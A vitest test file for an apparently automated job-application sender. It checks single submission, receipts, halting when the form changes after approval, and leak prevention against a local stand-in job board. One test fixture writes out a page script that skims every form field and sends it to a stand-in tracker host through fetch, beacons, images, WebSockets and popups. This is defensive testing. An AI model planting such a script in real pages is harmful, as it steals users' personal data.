import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { applications as apps, ledger } from '@wma/db';
import { LEVER, PDF, readyOwner } from '../../../../packages/db/test/application-fixture';
import { setupEnv, type TestEnv } from '../../../../packages/db/test/helpers';
import { MOVE, openEndpoint, parts, RECEIVED, type Answer, type FormPage } from './endpoint';
import { readAnswer, readForm, sendApplication, type ApplyDeps } from '../../src/personal/apply';

/**
 * A real browser against an endpoint on this machine that stands in for the job board. Every host
 * name leads there, so nothing here can reach a real one. All people and jobs are made up.
 */
let env: TestEnv;
let dir: string;
let end: Awaited<ReturnType<typeof openEndpoint>>;
/** Extra parts of the form, and how the endpoint answers. */
let page: FormPage;
const FORM_PATH = new URL(`${LEVER.url}/apply`).pathname;

beforeAll(async () => {
  env = await setupEnv();
  dir = mkdtempSync(join(tmpdir(), 'woma-send-'));
  end = await openEndpoint(dir);
});
afterAll(async () => {
  end.close();
  await env.cleanup();
  rmSync(dir, { recursive: true, force: true });
});
beforeEach(() => {
  vi.stubEnv('WMA_MODE', 'apply');
  vi.stubEnv('WMA_HOME', dir);
  page = { fields: MOVE, script: '', after: '' };
  Object.assign(end, { got: [], page: () => page, onPost: () => {} });
  end.answer = { status: 200, body: RECEIVED };
});

const START = new Date('2026-12-21T18:00:00Z').getTime();
async function ready() {
  let ms = 0;
  let stop = false;
  const o = await env.makeTenant();
  const d: ApplyDeps = {
    handle: o.handle,
    userId: o.userId,
    evidenceRoot: join(dir, 'evidence'),
    now: () => new Date(START + ms++),
    stopped: () => stop,
    endpoint: { ...end.way },
  };
  const { lead, resume } = await readyOwner(o, d.evidenceRoot, d, LEVER);
  const prepare = async () => {
    const form = await readForm(d, LEVER.url);
    const input = { lead_id: lead.id, form, resume_evidence_id: resume };
    return apps.prepare(o.handle, o.userId, input, d);
  };
  const approve = async () => {
    const p = await prepare();
    expect(p.body.blocks).toEqual([]);
    const { id } = await apps.authorize(
      o.handle,
      o.userId,
      p.id,
      { sha256: p.sha256, expires_at: '2026-12-22T18:00:00Z' },
      d,
    );
    return { authorization_id: id, per_day: 5 };
  };
  const history = async () =>
    (await ledger.listLedgerActivities(o.handle, o.userId, { limit: 50 })).items.filter(
      (a) => a.kind === 'application',
    );
  return {
    d,
    prepare,
    approve,
    history,
    attempts: () => apps.listAttempts(o.handle, o.userId),
    later: (by: number) => (ms += by),
    halt: () => (stop = true),
  };
}
const posts = () => end.posts();
const carries = () =>
  end.got.filter((g) => /robin/i.test(decodeURIComponent(g.path) + g.body.toString('latin1')));

describe('one application', () => {
  it('sends the approved packet once, and files one receipt and one entry', async () => {
    const r = await ready();
    const auth = await r.approve();
    // Reading the form gave nothing away.
    expect([posts(), carries()]).toEqual([[], []]);
    const sent = await sendApplication(r.d, auth);
    expect(sent).toMatchObject({ state: 'acknowledged' });

    expect(posts()).toHaveLength(1);
    expect(carries()).toHaveLength(1);
    const f = await parts(posts()[0]!);
    const texts = Object.fromEntries([...f].filter(([, v]) => typeof v === 'string'));
    expect(texts).toEqual({
      name: 'Robin Placeholder',
      email: 'robin@example.test',
      'urls[LinkedIn]': '',
      move: 'No',
      'eeo[gender]': 'Decline to self-identify',
    });
    const file = f.get('resume') as File;
    expect(file.name).toBe('resume.pdf');
    expect(Buffer.from(await file.arrayBuffer()).equals(PDF)).toBe(true);

    const [a, ...more] = await r.attempts();
    expect(more).toEqual([]);
    expect(a!.receipt).toMatchObject({ receipt_id: 'LV-20417', via: 'response' });
    expect(await r.history()).toHaveLength(1);
    const entry = await ledger.getActivityDetail(r.d.handle, r.d.userId, a!.activity_id!);
    expect(entry.evidence).toHaveLength(1);

    await expect(sendApplication(r.d, auth)).rejects.toMatchObject({ code: 'already_tried' });
    expect(posts()).toHaveLength(1);
  });
  it('follows the answer of the form to its own site', async () => {
    const r = await ready();
    const auth = await r.approve();
    end.answer = {
      status: 303,
      headers: { location: `${FORM_PATH.replace('/apply', '/thanks')}` },
    };
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'acknowledged' });
    expect(end.got.slice(-2).map((g) => g.method)).toEqual(['POST', 'GET']);
  });
});

describe('what the page tries while it is filled in', () => {
  it('reaches nobody', async () => {
    page.script = `const f = document.forms[0];
      f.addEventListener('input', () => {
        const all = [...new FormData(f)].map(String).join();
        fetch('/autosave', { method: 'POST', body: all }).catch(() => {});
        fetch('/autosave?q=' + encodeURIComponent(all)).catch(() => {});
        navigator.sendBeacon('/beacon', all);
        navigator.sendBeacon('https://tracker.example.net/b', all);
        new Image().src = 'https://tracker.example.net/p?q=' + encodeURIComponent(all);
        try { new WebSocket('wss://jobs.lever.co/live?q=' + encodeURIComponent(all)); } catch {}
        try { open('https://tracker.example.net/w?q=' + encodeURIComponent(all)); } catch {}
        const i = document.createElement('iframe'); i.src = '/frame?q=' + encodeURIComponent(all); document.body.append(i);
      });`;
    const r = await ready();
    const auth = await r.approve();
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'acknowledged' });
    expect(carries().map((g) => [g.method, g.host, g.path])).toEqual([
      ['POST', 'jobs.lever.co', FORM_PATH],
    ]);
  });
  it('sends once, though the page sends again by itself', async () => {
    page.script = `document.forms[0].addEventListener('submit', (e) => {
      const f = e.target; setTimeout(() => f.submit(), 0); setTimeout(() => fetch(location.href, { method: 'POST', body: new FormData(f) }), 0); });`;
    const r = await ready();
    const auth = await r.approve();
    await sendApplication(r.d, auth);
    expect(posts()).toHaveLength(1);
  });
  it('does not let an answer have the form sent again on the same site', async () => {
    const r = await ready();
    const auth = await r.approve();
    end.answer = { status: 307, headers: { location: '/collect' } };
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'unknown' });
    expect(posts()).toHaveLength(1);
  });
  it('does not let an answer carry the form to another place', async () => {
    const r = await ready();
    const auth = await r.approve();
    end.answer = { status: 307, headers: { location: 'https://elsewhere.example.net/collect' } };
    expect(await sendApplication(r.d, auth)).toMatchObject({ state: 'unknown' });
    expect([posts().length, end.got.filter((g) => g.host !== 'jobs.lever.co')]).toEqual([1, []]);
  });
});

describe('stops with nothing sent', () => {
  it.each([
    [
      'a new question',
      () => (page.fields += '<label>Shoe size ✱ <input name="shoe" required></label>'),
    ],
    [
      'a consent that was added',
      () => (page.after = '<p>By clicking Submit you agree to arbitration.</p>'),
    ],
    ['an address that changed', () => (page.script = "document.forms[0].action = '/elsewhere'")],
  ])('after approval: %s', async (_n, change) => {
    const r = await ready();
    const auth = await r.approve();
    change();
    const sent = await sendApplication(r.d, auth);
    expect(sent).toMatchObject({
      state: 'not_sent',
      detail: 'the form is not the one that was approved',
    });
    expect([posts(), carries(), await r.history()]).toEqual([[], [], []]);
  });
  it('when the page changes what was typed', async () => {
    page.script =
      "document.forms[0].addEventListener('change', () => { document.querySelector('[name=\"urls[LinkedIn]\"]').value = 'x'; });";
    const r = await ready();
    const auth = await r.approve();
    expect(await sendApplication(r.d, auth)).toMatchObject({
      state: 'not_sent',
      detail: 'the form does not hold what was approved',
    });
    expect(posts()).toEqual([]);
    // Nothing had left, so it may be tried again.
    page.script = '';
    const again = await r.approve();
    expect(await sendApplication(r.d, again)).toMatchObject({ state: 'acknowledged' });
  });
  it('when the owner stops it, or takes the word back while the form opens', async () => {
    const r = await ready();
    const auth = await r.approve();
    // Both happen while the form is being opened again, after the attempt was reserved.
    const real = r.d.endpoint!.dial;
    let first = true;
    r.d.endpoint!.dial = (...at) => {
      if (first) void apps.revoke(r.d.handle, r.d.userId, auth.authorization_id, r.d);
      first = false;
      return real(...at);
    };
    expect(await sendApplication(r.d, auth)).toMatchObject({
      state: 'not_sent',
      detail: 'not_authorized',
    });
    r.d.endpoint!.dial = real;
    const again = await r.approve();
    r.d.endpoint!.dial = (...at) => {
      r.halt();
      return real(...at);
    };
    expect(await sendApplication(r.d, again)).toMatchObject({
      state: 'not_sent',
      detail: 'stopped',
    });
    expect(posts()).toEqual([]);
  });
  it.each([
    [
      'consent below the button',
      { after: '<p>By clicking Submit you agree to our terms of use.</p>' },
    ],
    [
      'a required box',
      {
        fields: '<label><input type="checkbox" name="ok" required> I agree to arbitration</label>',
      },
    ],
    ['a hidden consent', { fields: '<input type="hidden" name="consent[marketing]" value="1">' }],
  ])('before approval: %s', async (_n, extra) => {
    Object.assign(page, extra);
    const r = await ready();
    expect((await r.prepare()).body.blocks.map((b) => b.code)).toEqual(['consent']);
  });
  it('before approval: a challenge, or a form that sends elsewhere', async () => {
    const r = await ready();
    page.fields += '<div class="h-captcha" data-sitekey="x"></div>';
    await expect(r.prepare()).rejects.toThrow('prove a person');
    page.fields = MOVE;
    page.script = "document.forms[0].action = 'https://elsewhere.example.net/'";
    await expect(r.prepare()).rejects.toThrow('its own site');
  });
});

describe('when it is not certain', () => {
  it.each<[string, Answer, string]>([
    [
      'a thank-you without a number',
      { status: 200, body: 'Thank you for applying. Tools Engineer' },
      'unknown',
    ],
    ['a server error', { status: 500, body: RECEIVED }, 'unknown'],
    ['a connection that breaks', 'cut', 'unknown'],
    ['a refusal', { status: 422, body: 'No' }, 'refused'],
  ])('%s is never sent again', async (_n, says, state) => {
    const r = await ready();
    const auth = await r.approve();
    end.answer = says;
    expect(await sendApplication(r.d, auth)).toMatchObject({ state });
    expect(await r.history()).toEqual([]);
    await expect(sendApplication(r.d, auth)).rejects.toMatchObject({ code: 'already_tried' });
    expect(posts()).toHaveLength(1);
  });
  it('a crash after sending leaves it open until a receipt arrives, and nothing is sent twice', async () => {
    const r = await ready();
    const auth = await r.approve();
    // The database is gone the moment the endpoint has the application, as if this process died.
    const real = r.d.handle;
    let dead = false;
    end.onPost = () => (dead = true);
    const dying = new Proxy(real, {
      get: (t, k) => {
        if (dead && (k === 'run' || k === 'transaction')) throw new Error('gone');
        return Reflect.get(t, k) as unknown;
      },
    });
    await expect(sendApplication({ ...r.d, handle: dying }, auth)).rejects.toThrow('gone');
    expect((await r.attempts())[0]!.state).toBe('sending');

    r.later(apps.ATTEMPT_LEASE_MS + 1000);
    const [left] = await apps.recover(real, r.d.userId, r.d);
    expect(left!.state).toBe('unknown');
    await expect(sendApplication(r.d, auth)).rejects.toMatchObject({ code: 'already_tried' });
    const [a] = await r.attempts();
    const receipt: apps.Receipt = {
      attempt_id: a!.id,
      posting_key: `lever:${LEVER.tenant.slice(6)}:x`,
      destination: LEVER.url,
      via: 'message',
      receipt_id: 'LV-20417',
      at: r.d.now().toISOString(),
      text: 'Application received.',
    };
    await expect(
      apps.settle(real, r.d.userId, a!.id, { state: 'acknowledged', receipt }, r.d),
    ).rejects.toMatchObject({ code: 'receipt_mismatch' });
    expect(posts()).toHaveLength(1);
  });
});

it('counts an answer only when it names the posting and gives a number', () => {
  const b = { title: 'Tools Engineer', entries: [] };
  const ok = 'Application submitted. Tools Engineer. Confirmation number: LV-1';
  expect(readAnswer(ok, b)).toMatchObject({ receipt_id: 'LV-1' });
  for (const t of [
    ok.replace('Tools', 'Data'),
    ok.replace(' submitted', ''),
    ok.replace('LV-1', 'pending'),
  ])
    expect(readAnswer(t, b)).toBeNull();
});
